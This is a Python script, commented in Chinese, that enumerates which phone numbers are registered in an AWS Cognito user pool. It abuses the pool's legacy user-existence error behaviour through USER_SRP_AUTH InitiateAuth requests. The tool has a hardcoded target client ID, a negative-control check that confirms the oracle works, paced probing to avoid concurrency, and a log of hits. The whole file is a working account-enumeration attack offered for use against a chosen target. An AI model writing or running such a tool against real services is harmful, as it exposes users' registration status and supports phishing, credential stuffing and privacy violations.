#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AWS Cognito USER_SRP_AUTH 手机号存在性 oracle（只读、无短信、无副作用）

适用池特征：
  - PreventUserExistenceErrors = LEGACY（旧行为，未开启统一错误）
  - 用户名 / 别名 = E.164 手机号（例 +12543207588）
  - public app client（无 client secret）

判据：
  200 {"ChallengeName":"PASSWORD_VERIFIER", ...}  -> EXISTS（已注册且已确认）
  400 {"__type":"UserNotFoundException", ...}     -> NOT_FOUND
  其他                                             -> UNKNOWN（见 README 原因表）

用法：
  python cognito_initiateauth_phone_enum.py +12543207588 +12543207999
  python cognito_initiateauth_phone_enum.py -f phones.txt --delay 1.7
"""
import argparse
import json
import random
import sys
import time
import urllib.error
import urllib.request

# ===== 按目标改这三项 =====
REGION = "us-west-2"
CLIENT_ID = "397mk1dvd6qmj4qibrf9137v4n"
# 可选：client 带 secret 时填，脚本自动补 SECRET_HASH
CLIENT_SECRET = ""

EP = "https://cognito-idp.%s.amazonaws.com/" % REGION
TARGET = "AWSCognitoIdentityProviderService.InitiateAuth"
# 负控：确定不存在的号码（换成目标国的保留测试号段）
NEGATIVE_CONTROL = "+12025550143"


def srp_a_hex(nbytes=384):
    """3072-bit 组内任意 768 位十六进制。
    实测服务端在用户查找前只做格式校验，随机值即可产生分叉；
    需要严格协议合规时可换成 g^a mod N。"""
    return "".join(random.choice("0123456789abcdef") for _ in range(nbytes * 2))


def secret_hash(username):
    import base64
    import hashlib
    import hmac
    msg = (username + CLIENT_ID).encode()
    return base64.b64encode(
        hmac.new(CLIENT_SECRET.encode(), msg, hashlib.sha256).digest()
    ).decode()


def probe(phone, timeout=20):
    params = {"USERNAME": phone, "SRP_A": srp_a_hex()}
    if CLIENT_SECRET:
        params["SECRET_HASH"] = secret_hash(phone)
    body = {
        "AuthFlow": "USER_SRP_AUTH",
        "ClientId": CLIENT_ID,
        "AuthParameters": params,
    }
    req = urllib.request.Request(
        EP,
        data=json.dumps(body).encode(),
        headers={
            "Content-Type": "application/x-amz-json-1.1",
            "X-Amz-Target": TARGET,
        },
        method="POST",
    )
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            code, raw = r.status, r.read()
    except urllib.error.HTTPError as e:
        code, raw = e.code, e.read()
    except Exception as e:  # 网络/代理问题
        return dict(verdict="ERROR", http=None, type=repr(e), ms=0, body="")
    ms = int((time.time() - t0) * 1000)
    txt = raw.decode("utf-8", "replace")
    try:
        j = json.loads(txt)
    except Exception:
        j = {}
    typ = (j.get("__type") or "").split("#")[-1]

    if code == 200 and j.get("ChallengeName") == "PASSWORD_VERIFIER":
        verdict = "EXISTS"
    elif code == 400 and typ == "UserNotFoundException":
        verdict = "NOT_FOUND"
    elif typ == "UserNotConfirmedException":
        # 号码在池中存在但未完成确认（是否出现取决于池配置）
        verdict = "EXISTS_UNCONFIRMED"
    else:
        verdict = "UNKNOWN"
    return dict(verdict=verdict, http=code, type=typ, ms=ms, body=txt[:500])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("phones", nargs="*", help="E.164 号码，例 +12543207588")
    ap.add_argument("-f", "--file", help="每行一个号码")
    ap.add_argument("--delay", type=float, default=1.7,
                    help="每发间隔秒（默认 1.7，勿并发）")
    ap.add_argument("--out", default="cognito_enum.jsonl")
    ap.add_argument("--skip-negctl", action="store_true")
    args = ap.parse_args()

    phones = list(args.phones)
    if args.file:
        with open(args.file, encoding="utf-8") as fh:
            phones += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    if not phones:
        print("need at least one phone", file=sys.stderr)
        return 2

    # 0) 负控：池若已开启 PreventUserExistenceErrors，负控会返回伪 PASSWORD_VERIFIER
    if not args.skip_negctl:
        neg = probe(NEGATIVE_CONTROL)
        print("[negctl] %s -> %s %s %s" % (NEGATIVE_CONTROL, neg["verdict"], neg["http"], neg["type"]))
        if neg["verdict"] == "EXISTS":
            print("!! 负控也返回 PASSWORD_VERIFIER：池已开启 PreventUserExistenceErrors，"
                  "oracle 失效，停止枚举。", file=sys.stderr)
            return 3
        if neg["verdict"] != "NOT_FOUND":
            print("!! 负控结果非 UserNotFoundException（%s）：检查 region/client/号码格式后再跑"
                  % neg["verdict"], file=sys.stderr)
            return 3
        time.sleep(args.delay)

    # 1) 逐号探测（零并发）
    hit = 0
    with open(args.out, "w", encoding="utf-8") as out:
        for i, phone in enumerate(phones):
            rec = probe(phone)
            rec["phone"] = phone
            print("%-16s %-18s http=%s %-24s %4dms" %
                  (phone, rec["verdict"], rec["http"], rec["type"], rec["ms"]))
            out.write(json.dumps(rec, ensure_ascii=False) + "\n")
            out.flush()
            if rec["verdict"].startswith("EXISTS"):
                hit += 1
            if i != len(phones) - 1:
                time.sleep(args.delay)
    print("[done] %d/%d exists; log=%s" % (hit, len(phones), args.out))
    return 0


if __name__ == "__main__":
    sys.exit(main())